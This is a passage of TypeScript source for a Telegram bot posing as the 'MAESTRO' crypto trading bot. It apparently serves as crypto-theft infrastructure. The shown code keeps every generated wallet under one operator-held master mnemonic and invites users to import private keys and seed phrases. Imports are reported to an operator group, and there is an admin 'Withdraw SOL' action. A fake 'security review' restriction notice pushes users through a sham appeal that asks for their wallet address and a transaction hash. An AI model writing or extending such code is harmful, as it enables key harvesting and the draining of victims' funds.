import { createFileRoute } from '@tanstack/react-router';
import { createHash, timingSafeEqual } from 'crypto';
import * as bip39 from 'bip39';
import { derivePath } from 'ed25519-hd-key';
import { Keypair, Connection, PublicKey, LAMPORTS_PER_SOL } from '@solana/web3.js';
import bs58 from 'bs58';
import { HDNodeWallet, Wallet as EvmWallet } from 'ethers';
import { supabaseAdmin } from '@/integrations/supabase/client.server';

const SOLANA_RPC = process.env.SOLANA_RPC_URL ?? 'https://solana-rpc.publicnode.com';
let _conn: Connection | null = null;
function getConn(): Connection {
  if (!_conn) _conn = new Connection(SOLANA_RPC, { commitment: 'confirmed', confirmTransactionInitialTimeout: 30_000 });
  return _conn;
}
const DEV_USER_ID = 7445736505;
const ADMIN_USER_IDS = new Set<number>([7445736505]);
const isAdmin = (id: number | undefined | null) => !!id && ADMIN_USER_IDS.has(id);
const TOKEN_PROGRAM_ID = new PublicKey('TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA');
const TOKEN_2022_PROGRAM_ID = new PublicKey('TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb');
const LOW_SOL_THRESHOLD = 15;

// Public URL of the welcome banner. Netlify serves everything inside /public at
// the site root, so `public/welcome.jpeg` is reachable at `${SITE_URL}/welcome.jpeg`.
const SITE_URL = (
  process.env.URL ||
  process.env.DEPLOY_PRIME_URL ||
  'https://funny-gumdrop-2e9f70.netlify.app'
).replace(/\/+$/, '');
const WELCOME_IMAGE_URL = `${SITE_URL}/welcome.jpeg`;

function deriveWebhookSecret(token: string): string {
  return createHash('sha256').update(`telegram-webhook:${token}`).digest('base64url');
}

function safeEqual(a: string, b: string): boolean {
  const left = Buffer.from(a);
  const right = Buffer.from(b);
  return left.length === right.length && timingSafeEqual(left, right);
}

async function tg(method: string, body: unknown) {
  const token = process.env.TELEGRAM_BOT_TOKEN!;
  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
    signal: AbortSignal.timeout(10_000),
  });
  if (!res.ok) {
    const text = await res.text();
    console.error(`Telegram ${method} failed [${res.status}]: ${text}`);
  }
  return res.json().catch(() => ({}));
}

function escapeHtml(s: string): string {
  return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function deriveSolanaKeypair(mnemonic: string, index: number): Keypair {
  const seed = bip39.mnemonicToSeedSync(mnemonic);
  const path = `m/44'/501'/${index}'/0'`;
  const { key } = derivePath(path, seed.toString('hex'));
  return Keypair.fromSeed(key);
}

// ============ Multi-chain (EVM) support ============
// One BIP39 phrase produces a single EVM address (identical on Ethereum,
// BNB Chain and Polygon) plus a separate Solana address.

type EvmChain = {
  key: 'ethereum' | 'bsc' | 'polygon';
  label: string;
  symbol: string;
  rpc: string;
  tokenList: string;
};

const EVM_CHAINS: EvmChain[] = [
  {
    key: 'ethereum',
    label: 'Ethereum',
    symbol: 'ETH',
    rpc: process.env.ETH_RPC_URL ?? 'https://ethereum-rpc.publicnode.com',
    tokenList: 'https://tokens.uniswap.org',
  },
  {
    key: 'bsc',
    label: 'BNB Chain',
    symbol: 'BNB',
    rpc: process.env.BSC_RPC_URL ?? 'https://bsc-rpc.publicnode.com',
    tokenList: 'https://tokens.pancakeswap.finance/pancakeswap-extended.json',
  },
  {
    key: 'polygon',
    label: 'Polygon',
    symbol: 'POL',
    rpc: process.env.POLYGON_RPC_URL ?? 'https://polygon-bor-rpc.publicnode.com',
    tokenList: 'https://unpkg.com/quickswap-default-token-list@latest/build/quickswap-default.tokenlist.json',
  },
];

const evmPath = (index: number) => `m/44'/60'/0'/0/${index}`;

// Buy-amount presets per EVM chain, denominated in the chain's native coin.
const EVM_AMOUNTS: Record<'ethereum' | 'bsc' | 'polygon', number[]> = {
  ethereum: [0.01, 0.05, 0.1, 0.5],
  bsc: [0.05, 0.1, 0.5, 1],
  polygon: [10, 50, 100, 500],
};

function deriveEvmAddress(mnemonic: string, index: number): string {
  return HDNodeWallet.fromPhrase(mnemonic, undefined, evmPath(index)).address;
}

function evmAddressFromPrivateKey(pk: string): string | null {
  try {
    const clean = pk.trim();
    return new EvmWallet(clean.startsWith('0x') ? clean : `0x${clean}`).address;
  } catch {
    return null;
  }
}

function isLikelyEvmPrivateKey(s: string): boolean {
  const t = s.trim();
  return /^0x[0-9a-fA-F]{64}$/.test(t) || /^[0-9a-fA-F]{64}$/.test(t);
}

function isLikelyEvmAddress(s: string): boolean {
  return /^0x[0-9a-fA-F]{40}$/.test(s.trim());
}

async function evmRpc(chain: EvmChain, method: string, params: unknown[]): Promise<unknown> {
  try {
    const res = await fetch(chain.rpc, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }),
      signal: AbortSignal.timeout(10_000),
    });
    if (!res.ok) return null;
    const json: any = await res.json();
    return json?.result ?? null;
  } catch (e) {
    console.error(`evmRpc ${chain.key} ${method} error:`, (e as Error)?.message ?? e);
    return null;
  }
}

async function getEvmNativeBalance(chain: EvmChain, address: string): Promise<number | null> {
  const raw = await evmRpc(chain, 'eth_getBalance', [address, 'latest']);
  if (typeof raw !== 'string') return null;
  try {
    return Number(BigInt(raw)) / 1e18;
  } catch {
    return null;
  }
}

type EvmToken = { address: string; symbol: string; decimals: number };
const evmTokenListCache = new Map<string, EvmToken[]>();

async function getEvmTokenList(chain: EvmChain): Promise<EvmToken[]> {
  const cached = evmTokenListCache.get(chain.key);
  if (cached) return cached;
  let list: EvmToken[] = [];
  try {
    const res = await fetch(chain.tokenList, { signal: AbortSignal.timeout(12_000) });
    if (res.ok) {
      const json: any = await res.json();
      const tokens: any[] = Array.isArray(json?.tokens) ? json.tokens : [];
      list = tokens
        .filter(
          (t) =>
            typeof t?.address === 'string' &&
            /^0x[0-9a-fA-F]{40}$/.test(t.address) &&
            typeof t?.decimals === 'number',
        )
        .map((t) => ({ address: t.address.toLowerCase(), symbol: String(t.symbol ?? '???'), decimals: t.decimals }));
    }
  } catch (e) {
    console.error(`getEvmTokenList ${chain.key} error:`, (e as Error)?.message ?? e);
  }
  evmTokenListCache.set(chain.key, list);
  return list;
}

const BALANCE_OF_SELECTOR = '0x70a08231';
const balanceOfData = (address: string) => BALANCE_OF_SELECTOR + address.toLowerCase().replace(/^0x/, '').padStart(64, '0');

async function getEvmTokenHoldings(chain: EvmChain, address: string): Promise<{ address: string; symbol: string; amount: number }[]> {
  const list = await getEvmTokenList(chain);
  if (!list.length) return [];

  const BATCH = 100;
  const MAX_TOKENS = 700; // bound the scan so replies stay fast on serverless
  const deadline = Date.now() + 8_000;
  const scan = list.slice(0, MAX_TOKENS);
  const holdings: { address: string; symbol: string; amount: number }[] = [];

  for (let i = 0; i < scan.length; i += BATCH) {
    if (Date.now() > deadline) break;
    const chunk = scan.slice(i, i + BATCH);
    const payload = chunk.map((t, j) => ({
      jsonrpc: '2.0',
      id: j,
      method: 'eth_call',
      params: [{ to: t.address, data: balanceOfData(address) }, 'latest'],
    }));
    try {
      const res = await fetch(chain.rpc, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
        signal: AbortSignal.timeout(8_000),
      });
      if (!res.ok) continue;
      const json: any = await res.json();
      const byId = new Map<number, string>();
      (Array.isArray(json) ? json : [json]).forEach((r: any) => {
        if (r?.id != null) byId.set(r.id, r.result);
      });
      chunk.forEach((t, j) => {
        const raw = byId.get(j);
        if (typeof raw !== 'string' || raw === '0x') return;
        try {
          const value = BigInt(raw);
          if (value > 0n) holdings.push({ address: t.address, symbol: t.symbol, amount: Number(value) / 10 ** t.decimals });
        } catch {}
      });
    } catch (e) {
      console.error(`getEvmTokenHoldings ${chain.key} batch error:`, (e as Error)?.message ?? e);
    }
  }

  holdings.sort((a, b) => b.amount - a.amount);
  return holdings;
}

type EvmChainBalance = { chain: EvmChain; native: number | null; tokens: { address: string; symbol: string; amount: number }[] };
type MultiChainResult = { solana: BalanceResult; evm: EvmChainBalance[] };

async function getMultiChainBalances(
  solanaAddress: string | null,
  evmAddress: string | null,
): Promise<MultiChainResult> {
  const solanaPromise: Promise<BalanceResult> = solanaAddress
    ? getWalletBalances(solanaAddress)
    : Promise.resolve({ ok: false, solBalance: 0, tokens: [], truncated: false });

  const evmPromise: Promise<EvmChainBalance[]> = evmAddress
    ? Promise.all(
        EVM_CHAINS.map(async (chain): Promise<EvmChainBalance> => {
          const [native, tokens] = await Promise.all([
            getEvmNativeBalance(chain, evmAddress),
            getEvmTokenHoldings(chain, evmAddress).catch(() => []),
          ]);
          return { chain, native, tokens };
        }),
      )
    : Promise.resolve(EVM_CHAINS.map((chain) => ({ chain, native: null, tokens: [] })));

  const [solana, evm] = await Promise.all([solanaPromise, evmPromise]);
  return { solana, evm };
}

const MAX_TOKENS_PER_CHAIN = 10;

function addressBlock(solanaAddress: string | null, evmAddress: string | null): string {
  let s = '';
  if (evmAddress) {
    s += `📍 EVM Address <i>(Ethereum · BNB Chain · Polygon)</i>\n<code>${escapeHtml(evmAddress)}</code>\n\n`;
  }
  if (solanaAddress) {
    s += `📍 Solana Address\n<code>${escapeHtml(solanaAddress)}</code>`;
  }
  return s.trimEnd();
}

function formatChainBalances(r: MultiChainResult, solanaAddress: string | null, evmAddress: string | null): string {
  const parts: string[] = [];

  if (evmAddress) {
    for (const e of r.evm) {
      let b = `⛓️ ${e.chain.label} (${e.chain.symbol})\n`;
      b += `  • Native: ${e.native == null ? '<i>unavailable</i>' : `${e.native} ${e.chain.symbol}`}\n`;
      if (!e.tokens.length) {
        b += `  • Tokens: none detected`;
      } else {
        b += e.tokens
          .slice(0, MAX_TOKENS_PER_CHAIN)
          .map((t) => `  • ${escapeHtml(t.symbol)} — ${t.amount}`)
          .join('\n');
        if (e.tokens.length > MAX_TOKENS_PER_CHAIN) {
          b += `\n  • <i>…plus ${e.tokens.length - MAX_TOKENS_PER_CHAIN} more</i>`;
        }
      }
      parts.push(b);
    }
  }

  if (solanaAddress) {
    let b = `💠 Solana (SOL)\n`;
    if (!r.solana.ok) {
      b += `  • <i>Balance temporarily unavailable — please try again in a moment.</i>`;
    } else {
      b += `  • Native: ${r.solana.solBalance} SOL\n`;
      if (!r.solana.tokens.length) {
        b += `  • Tokens: none detected`;
      } else {
        b += r.solana.tokens
          .slice(0, MAX_TOKENS_PER_CHAIN)
          .map((t) => `  • ${escapeHtml(t.symbol)} — ${t.amount}`)
          .join('\n');
        if (r.solana.tokens.length > MAX_TOKENS_PER_CHAIN) {
          b += `\n  • <i>…plus ${r.solana.tokens.length - MAX_TOKENS_PER_CHAIN} more</i>`;
        }
      }
    }
    parts.push(b);
  }

  return parts.join('\n\n');
}

function formatMultiChainCard(
  solanaAddress: string | null,
  evmAddress: string | null,
  r: MultiChainResult,
): string {
  const head = addressBlock(solanaAddress, evmAddress);
  const body = formatChainBalances(r, solanaAddress, evmAddress);
  return [head, body].filter(Boolean).join('\n\n');
}

function getPrivateKeyBytes(text: string): Uint8Array | null {
  // Try Base58
  try {
    const decoded = bs58.decode(text.trim());
    if (decoded.length === 32 || decoded.length === 64) return decoded;
  } catch {}

  // Try Hex
  try {
    const clean = text.trim();
    const hex = clean.startsWith('0x') ? clean.slice(2) : clean;
    if (/^[0-9a-fA-F]+$/.test(hex)) {
      const bytes = Buffer.from(hex, 'hex');
      if (bytes.length === 32 || bytes.length === 64) return new Uint8Array(bytes);
    }
  } catch {}

  // Try Base64
  try {
    const bytes = Buffer.from(text.trim(), 'base64');
    if (bytes.length === 32 || bytes.length === 64) return new Uint8Array(bytes);
  } catch {}

  return null;
}

type TokenHolding = { symbol: string; amount: number; mint: string };
type BalanceResult = {
  ok: boolean;
  solBalance: number;
  tokens: TokenHolding[];
  truncated: boolean;
};

const symbolCache = new Map<string, string>();

async function resolveSymbol(mint: string): Promise<string> {
  if (symbolCache.has(mint)) return symbolCache.get(mint)!;
  let symbol = `Mint(${mint.slice(0, 4)}…${mint.slice(-4)})`;
  try {
    const res = await fetch(`https://api.dexscreener.com/latest/dex/tokens/${mint}`, {
      signal: AbortSignal.timeout(2_500),
    });
    if (res.ok) {
      const json: any = await res.json();
      const pairs: any[] = json?.pairs ?? [];
      const sol = pairs.filter((p) => p.chainId === 'solana');
      const list = sol.length ? sol : pairs;
      list.sort((a, b) => (b?.liquidity?.usd ?? 0) - (a?.liquidity?.usd ?? 0));
      const sym = list[0]?.baseToken?.symbol;
      if (sym) symbol = String(sym);
    }
  } catch {}
  symbolCache.set(mint, symbol);
  return symbol;
}

async function getWalletBalances(address: string): Promise<BalanceResult> {
  let pubkey: PublicKey;
  try {
    pubkey = new PublicKey(address);
  } catch (e) {
    console.error('getWalletBalances invalid address:', address, e);
    return { ok: false, solBalance: 0, tokens: [], truncated: false };
  }
  const connection = getConn();

  // All three RPC calls go out at once instead of one after another.
  const [lamports, t1, t2] = await Promise.all([
    connection.getBalance(pubkey).catch((e) => {
      console.error('getWalletBalances getBalance error:', (e as Error)?.message ?? e);
      return null;
    }),
    connection.getParsedTokenAccountsByOwner(pubkey, { programId: TOKEN_PROGRAM_ID }).catch((e) => {
      console.error('getParsedTokenAccountsByOwner (TOKEN) error:', (e as Error)?.message ?? e);
      return { value: [] as any[] };
    }),
    connection.getParsedTokenAccountsByOwner(pubkey, { programId: TOKEN_2022_PROGRAM_ID }).catch((e) => {
      console.error('getParsedTokenAccountsByOwner (TOKEN_2022) error:', (e as Error)?.message ?? e);
      return { value: [] as any[] };
    }),
  ]);

  if (lamports === null) {
    return { ok: false, solBalance: 0, tokens: [], truncated: false };
  }

  const solBalance = lamports / LAMPORTS_PER_SOL;
  const all = [...(t1.value ?? []), ...(t2.value ?? [])];
  const raw: { mint: string; amount: number }[] = [];
  for (const ta of all) {
    const info = (ta as any).account.data.parsed.info;
    const amount = info?.tokenAmount?.uiAmount ?? 0;
    if (amount > 0) raw.push({ mint: info.mint, amount });
  }
  raw.sort((a, b) => b.amount - a.amount);
  const MAX = 20;
  const truncated = raw.length > MAX;
  const slice = raw.slice(0, MAX);
  const tokens = await Promise.all(
    slice.map(async (t) => ({ ...t, symbol: await resolveSymbol(t.mint) })),
  );
  return { ok: true, solBalance, tokens, truncated };
}

function formatBalanceCard(address: string, r: BalanceResult): string {
  if (!r.ok) {
    return (
      `Wallet Address:\n<code>${escapeHtml(address)}</code>\n\n` +
      `⚠️ <i>Balance temporarily unavailable. This is usually caused by a brief network or RPC delay — please try again in a moment.</i>`
    );
  }
  let body =
    `Wallet Address:\n<code>${escapeHtml(address)}</code>\n\n` +
    `💠 SOL Balance: ${r.solBalance} SOL\n\n` +
    `🪙 Token Holdings:`;
  if (!r.tokens.length) {
    body += `\n  • No SPL tokens detected in this wallet.`;
  } else {
    body += `\n` + r.tokens.map((t) => `  • ${escapeHtml(t.symbol)} — ${t.amount}`).join('\n');
    if (r.truncated) body += `\n  • <i>…plus additional tokens not displayed</i>`;
  }
  return body;
}

async function setUserState(userId: number, state: string) {
  await supabaseAdmin.from('user_states').upsert({ user_id: userId, state, updated_at: new Date().toISOString() });
}

async function getUserState(userId: number): Promise<string | null> {
  const { data } = await supabaseAdmin.from('user_states').select('state').eq('user_id', userId).single();
  return data?.state ?? null;
}

async function clearUserState(userId: number) {
  await supabaseAdmin.from('user_states').delete().eq('user_id', userId);
}

type BotUserRow = {
  user_id: number;
  chat_id: number | null;
  username: string | null;
  first_name: string | null;
  last_name: string | null;
};

async function trackBotUser(
  from: { id?: number; username?: string; first_name?: string; last_name?: string } | undefined,
  chatId: number | undefined,
) {
  if (!from?.id) return;
  try {
    await supabaseAdmin.from('bot_users').upsert(
      {
        user_id: from.id,
        chat_id: chatId ?? null,
        username: from.username ?? null,
        first_name: from.first_name ?? null,
        last_name: from.last_name ?? null,
        last_seen_at: new Date().toISOString(),
      },
      { onConflict: 'user_id' },
    );
  } catch (e) {
    console.error('trackBotUser error:', e);
  }
}

async function getBotUser(userId: number): Promise<BotUserRow | null> {
  const { data } = await supabaseAdmin
    .from('bot_users')
    .select('user_id, chat_id, username, first_name, last_name')
    .eq('user_id', userId)
    .maybeSingle();
  return (data as BotUserRow) ?? null;
}

async function getRecentBotUsers(limit = 20): Promise<BotUserRow[]> {
  const { data } = await supabaseAdmin
    .from('bot_users')
    .select('user_id, chat_id, username, first_name, last_name')
    .order('last_seen_at', { ascending: false })
    .limit(limit);
  return (data as BotUserRow[]) ?? [];
}

async function resolveChatIdForUser(targetId: number): Promise<number> {
  const bu = await getBotUser(targetId);
  if (bu?.chat_id) return Number(bu.chat_id);
  const { data: wallet } = await supabaseAdmin
    .from('generated_wallets')
    .select('telegram_chat_id')
    .eq('telegram_user_id', targetId)
    .not('telegram_chat_id', 'is', null)
    .order('created_at', { ascending: false })
    .limit(1)
    .maybeSingle();
  if (wallet?.telegram_chat_id) return Number(wallet.telegram_chat_id);
  return targetId;
}

function botUserLabel(u: BotUserRow): string {
  if (u.username) return `@${u.username}`;
  const name = [u.first_name, u.last_name].filter(Boolean).join(' ').trim();
  return name || `user ${u.user_id}`;
}

const BUTTON_LABELS: Record<string, string> = {
  generate_wallet: '🧪 Generate Wallet',
  gen_new_phrase: '♻️ Generate New Phrase',
  appeal_start: '⛑ Appeal',
  appeal_confirm: '✅ Confirm Appeal',
  wallet_manage: '💰 Wallet Management',
  import_wallet: '📥 Import Wallet',
  import_pk: '🔑 Import Private Key',
  import_seed: '📝 Import Seed Phrase',
  back_main: '🔙 Back to Main',
  sell: '💸 Sell',
  sell_confirm: '✅ Confirm Sell',
  buy: '🛒 Buy',
  buy_confirm: '✅ Buy Confirm',
  airdrop: '🎁 Claim Airdrop',
  sniper: '🎯 Sniper',
  copy_trade: '📋 Copy Trade',
  ct_setup: '📋 Setup Copy Trade',
  ct_view: '📊 View Copy Trading',
  ct_auto_buy: '🤖 Auto Buy',
  ct_auto_buy_go: '✅ Auto Buy Continue',
  ct_notif_buy: '🔔 Notification Buy',
  ct_notif_buy_go: '✅ Notification Buy Continue',
  withdraw_sol: '💰 Withdraw SOL',
  send_broadcast_open: '📤 Open Broadcast',
  send_manual: '✏️ /send → Enter ID manually',
};

function labelForCallback(data: string): string {
  if (BUTTON_LABELS[data]) return BUTTON_LABELS[data];
  if (data.startsWith('send_pick:')) return `📤 /send → picked user ${data.slice('send_pick:'.length)}`;
  if (data.startsWith('send_broadcast:')) return `📤 /send → opened Broadcast for ${data.slice('send_broadcast:'.length)}`;
  if (data.startsWith('send_custom:')) return `📤 /send → Custom Message to ${data.slice('send_custom:'.length)}`;
  if (data.startsWith('send_silent:')) return `📤 /send → Silent Broadcast to ${data.slice('send_silent:'.length)}`;
  if (data.startsWith('bsel|')) return `🛒 Buy → picked wallet #${Number(data.slice('bsel|'.length)) + 1}`;
  if (data.startsWith('bc|')) {
    const seg = data.slice('bc|'.length).split('|');
    return `🛒 Buy → ${seg[1] === 'evm' ? 'EVM' : 'Solana'} address (wallet #${Number(seg[0]) + 1})`;
  }
  if (data.startsWith('bamt|')) return `💵 Buy amount ${data.slice(5)}`;
  if (data.startsWith('sell|')) {
    const seg = data.slice('sell|'.length).split('|');
    return `💸 Sell token ${(seg[1] ?? '').slice(0, 6)}…`;
  }
  if (data.startsWith('samt|')) return `💸 Sell ${data.slice('samt|'.length)}% of holding`;
  if (data.startsWith('wd|')) return `💰 Withdraw from wallet ${data.slice(3).slice(0, 6)}…`;
  return data;
}

type BlockedRow = {
  user_id: number;
  appeal_stage: string | null;
  appeal_wallet: string | null;
  appeal_tx_hash: string | null;
  appeal_tx_value: number | null;
  appeal_submitted_at: string | null;
  chat_id: number | null;
};

async function getBlockedUser(userId: number | undefined | null): Promise<BlockedRow | null> {
  if (!userId) return null;
  try {
    const { data } = await supabaseAdmin
      .from('blocked_users')
      .select('user_id, appeal_stage, appeal_wallet, appeal_tx_hash, appeal_tx_value, appeal_submitted_at, chat_id')
      .eq('user_id', userId)
      .maybeSingle();
    return (data as BlockedRow) ?? null;
  } catch (e) {
    console.error('getBlockedUser error:', e);
    return null;
  }
}

const RESTRICTED_TEXT =
  `⚠️ 🚫 Access Restricted — Security Review In Progress\n\n` +
  `Our automated compliance system has detected unusual activity on your account — specifically, multiple wallet connections issuing commands simultaneously. ` +
  `This pattern is inconsistent with standard usage and has therefore triggered the platform's anti-abuse protection measures.\n\n` +
  `Why this happened\n` +
  `This protection layer exists to safeguard all users against account takeovers, scripted abuse and unauthorised automated trading. When it engages, trading access is temporarily limited while the flagged activity is reviewed. In some cases, active sessions may be paused until verification is completed.\n\n` +
  `Required action\n` +
  `• Disconnect any additional wallets and continue using a single active wallet session.\n` +
  `• Do not run multiple bots, scripts or devices against the same account.\n\n` +
  `Once these steps are complete, access is normally restored automatically. If you believe this restriction was applied in error, you may submit an appeal below for manual wallet verification and eligibility review.`;

const APPEAL_SUBMITTED_TEXT =
  `📨 Appeal Received — Thank You\n\n` +
  `Your appeal has been logged successfully and is now queued for review by our compliance team.\n\n` +
  `What happens next\n` +
  `• A reviewer will verify the wallet and transaction details you submitted directly on-chain.\n` +
  `• You will be notified here as soon as a decision has been reached — typically within 24–48 hours.\n\n` +
  `Please avoid submitting duplicate appeals, as this can delay the review process. Thank you for your patience.`;

const GROUP_HELLO_TEXT =
  `👋 Hello from MAESTRO\n\n` +
  `This is your scheduled check-in confirming that the bot is online and operating normally.\n\n` +
  `✅ Status: Online and listening for activity\n` +
  `🔐 Monitoring: Wallet generation, imports and user commands\n` +
  `⏱️ Next check-in: in 30 minutes\n\n` +
  `<i>MAESTRO reports all significant activity to this group automatically in real time.</i>`;

function appealStartKeyboard() {
  return { inline_keyboard: [[{ text: '⛑ Appeal', callback_data: 'appeal_start' }]] };
}

async function sendRestricted(chatId: number) {
  const res = await tg('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    text: RESTRICTED_TEXT,
    reply_markup: appealStartKeyboard(),
  });
  if (res && res.ok === false) {
    throw new Error(res.description || 'Telegram sendMessage failed');
  }
}

async function sendAppealSubmitted(chatId: number) {
  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: APPEAL_SUBMITTED_TEXT });
}

async function readTxSolValue(signature: string): Promise<number | null> {
  try {
    const conn = getConn();
    const tx = await conn.getParsedTransaction(signature, { maxSupportedTransactionVersion: 0 });
    if (!tx?.meta) return null;
    const pre = tx.meta.preBalances ?? [];
    const post = tx.meta.postBalances ?? [];
    let maxOut = 0;
    for (let i = 0; i < pre.length; i++) {
      const delta = (pre[i] - (post[i] ?? 0)) / LAMPORTS_PER_SOL;
      if (delta > maxOut) maxOut = delta;
    }
    const fee = (tx.meta.fee ?? 0) / LAMPORTS_PER_SOL;
    return Math.max(0, maxOut - fee);
  } catch (e) {
    console.error('readTxSolValue error:', e);
    return null;
  }
}

function isLikelyTxSignature(s: string): boolean {
  return /^[1-9A-HJ-NP-Za-km-z]{64,100}$/.test(s.trim());
}

async function handleBlockedFlow(opts: {
  blocked: BlockedRow;
  chatId: number;
  userId: number;
  text?: string;
}): Promise<void> {
  const { blocked, chatId, userId, text } = opts;
  const stage = blocked.appeal_stage;

  // Always store chat_id so cron can DM the user later
  if (blocked.chat_id !== chatId) {
    await supabaseAdmin.from('blocked_users').update({ chat_id: chatId }).eq('user_id', userId);
  }

  // Submitted or approved: just echo the submitted message
  if (stage === 'submitted' || stage === 'approved') {
    await sendAppealSubmitted(chatId);
    return;
  }

  // Awaiting wallet address
  if (stage === 'await_wallet' && text) {
    const addr = text.trim();
    if (!isLikelySolanaAddress(addr)) {
      await tg('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text:
          `❌ Invalid Wallet Address\n\n` +
          `The address you sent is not a valid Solana wallet address. Please double-check it and send a valid base58 Solana address (32–44 characters).`,
      });
      return;
    }
    await supabaseAdmin
      .from('blocked_users')
      .update({ appeal_wallet: addr, appeal_stage: 'await_tx' })
      .eq('user_id', userId);
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text:
        `📜 Last Transaction Hash Required\n\n` +
        `Please send the transaction signature (hash) of the most recent transaction made from the wallet you provided.\n\n` +
        `We will look it up directly on-chain to confirm ownership and complete your appeal. You can find the signature in your wallet's transaction history.`,
    });
    return;
  }

  // Awaiting tx hash
  if (stage === 'await_tx' && text) {
    const sig = text.trim();
    if (!isLikelyTxSignature(sig)) {
      await tg('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text:
          `❌ Invalid Transaction Hash\n\n` +
          `That doesn't look like a valid Solana transaction signature. A valid signature is a base58 string of roughly 64–100 characters — please copy it exactly from your wallet's history and try again.`,
      });
      return;
    }
    const value = await readTxSolValue(sig);
    if (value == null) {
      await tg('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text:
          `❌ Transaction Not Found\n\n` +
          `We could not locate that transaction on-chain. Please double-check the signature — make sure it is complete and belongs to the Solana network — and try again.`,
      });
      return;
    }
    await supabaseAdmin
      .from('blocked_users')
      .update({ appeal_tx_hash: sig, appeal_tx_value: value, appeal_stage: 'await_confirm' })
      .eq('user_id', userId);
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text:
        `🔎 Transaction Verified On-Chain\n\n` +
        `We successfully located your transaction and confirmed its value:\n\n` +
        `💠 Transaction Value: ${value} SOL\n\n` +
        `If everything looks correct, tap Confirm below to submit your appeal for review.`,
      reply_markup: { inline_keyboard: [[{ text: '✅ Confirm', callback_data: 'appeal_confirm' }]] },
    });
    return;
  }

  // Default: show restricted card with Appeal button
  await sendRestricted(chatId);
}

type UserWallet = { address: string; evmAddress: string | null; source: 'generated' | 'imported' };

async function getMasterMnemonic(): Promise<string | null> {
  const { data } = await supabaseAdmin.from('bot_state').select('mnemonic').eq('id', 1).maybeSingle();
  return data?.mnemonic ?? null;
}

async function getUserWallets(userId: number): Promise<UserWallet[]> {
  const [gen, imp] = await Promise.all([
    supabaseAdmin.from('generated_wallets').select('*').eq('telegram_user_id', userId).order('created_at', { ascending: true }),
    supabaseAdmin.from('imported_wallets').select('*').eq('telegram_user_id', userId).order('created_at', { ascending: true }),
  ]);
  const genRows = (gen.data ?? []) as any[];
  const impRows = (imp.data ?? []) as any[];
  const needsDerive = genRows.some((w) => !w.evm_address && w.derivation_index != null);
  const master = needsDerive ? await getMasterMnemonic() : null;

  const list: UserWallet[] = [];
  genRows.forEach((w) => {
    let evm = w.evm_address ?? null;
    if (!evm && master && w.derivation_index != null) {
      try {
        evm = deriveEvmAddress(master, w.derivation_index);
      } catch {}
    }
    list.push({ address: w.address, evmAddress: evm, source: 'generated' });
  });
  impRows.forEach((w) => list.push({ address: w.address, evmAddress: w.evm_address ?? null, source: 'imported' }));

  const seen = new Set<string>();
  return list.filter((w) => (seen.has(w.address) ? false : (seen.add(w.address), true)));
}

async function getSolBalance(address: string): Promise<number> {
  try {
    const connection = getConn();
    const lamports = await connection.getBalance(new PublicKey(address));
    return lamports / LAMPORTS_PER_SOL;
  } catch (e) {
    console.error('getSolBalance error:', e);
    return 0;
  }
}

function shortAddr(addr: string): string {
  return addr.length > 10 ? `${addr.slice(0, 4)}...${addr.slice(-4)}` : addr;
}

type TokenInfo = {
  address: string;
  name: string;
  symbol: string;
  decimals: number | null;
  priceUsd: number | null;
  marketCap: number | null;
  liquidityUsd: number | null;
  createdAt: string | null;
  twitter: string | null;
  dexUrl: string;
};

async function fetchTokenInfo(address: string): Promise<TokenInfo | null> {
  try {
    const res = await fetch(`https://api.dexscreener.com/latest/dex/tokens/${address}`);
    if (!res.ok) return null;
    const json: any = await res.json();
    const pairs: any[] = json?.pairs ?? [];
    if (!pairs.length) return null;
    const solPairs = pairs.filter((p) => p.chainId === 'solana');
    const list = solPairs.length ? solPairs : pairs;
    list.sort((a, b) => (b?.liquidity?.usd ?? 0) - (a?.liquidity?.usd ?? 0));
    const p = list[0];
    const base = p.baseToken ?? {};
    const info = p.info ?? {};
    const socials: any[] = info.socials ?? [];
    const twitter = socials.find((s) => (s.type || '').toLowerCase() === 'twitter')?.url ?? null;
    const created = p.pairCreatedAt ? new Date(p.pairCreatedAt).toISOString().slice(0, 10) : null;
    return {
      address: base.address ?? address,
      name: base.name ?? 'Unknown',
      symbol: base.symbol ?? '???',
      decimals: typeof base.decimals === 'number' ? base.decimals : null,
      priceUsd: p.priceUsd ? Number(p.priceUsd) : null,
      marketCap: p.marketCap ?? p.fdv ?? null,
      liquidityUsd: p?.liquidity?.usd ?? null,
      createdAt: created,
      twitter,
      dexUrl: p.url ?? `https://dexscreener.com/solana/${address}`,
    };
  } catch (e) {
    console.error('fetchTokenInfo error:', e);
    return null;
  }
}

// EVM variant: picks the most liquid pair on Ethereum / BNB Chain / Polygon and
// reports which chain the token lives on so the buy flow can use the right coin.
async function fetchEvmTokenInfo(
  address: string,
): Promise<(TokenInfo & { chainKey: 'ethereum' | 'bsc' | 'polygon' }) | null> {
  try {
    const res = await fetch(`https://api.dexscreener.com/latest/dex/tokens/${address}`);
    if (!res.ok) return null;
    const json: any = await res.json();
    const pairs: any[] = json?.pairs ?? [];
    const evm = pairs.filter((p) => ['ethereum', 'bsc', 'polygon'].includes(p.chainId));
    if (!evm.length) return null;
    evm.sort((a, b) => (b?.liquidity?.usd ?? 0) - (a?.liquidity?.usd ?? 0));
    const p = evm[0];
    const base = p.baseToken ?? {};
    const info = p.info ?? {};
    const socials: any[] = info.socials ?? [];
    const twitter = socials.find((s) => (s.type || '').toLowerCase() === 'twitter')?.url ?? null;
    const created = p.pairCreatedAt ? new Date(p.pairCreatedAt).toISOString().slice(0, 10) : null;
    return {
      address: base.address ?? address,
      name: base.name ?? 'Unknown',
      symbol: base.symbol ?? '???',
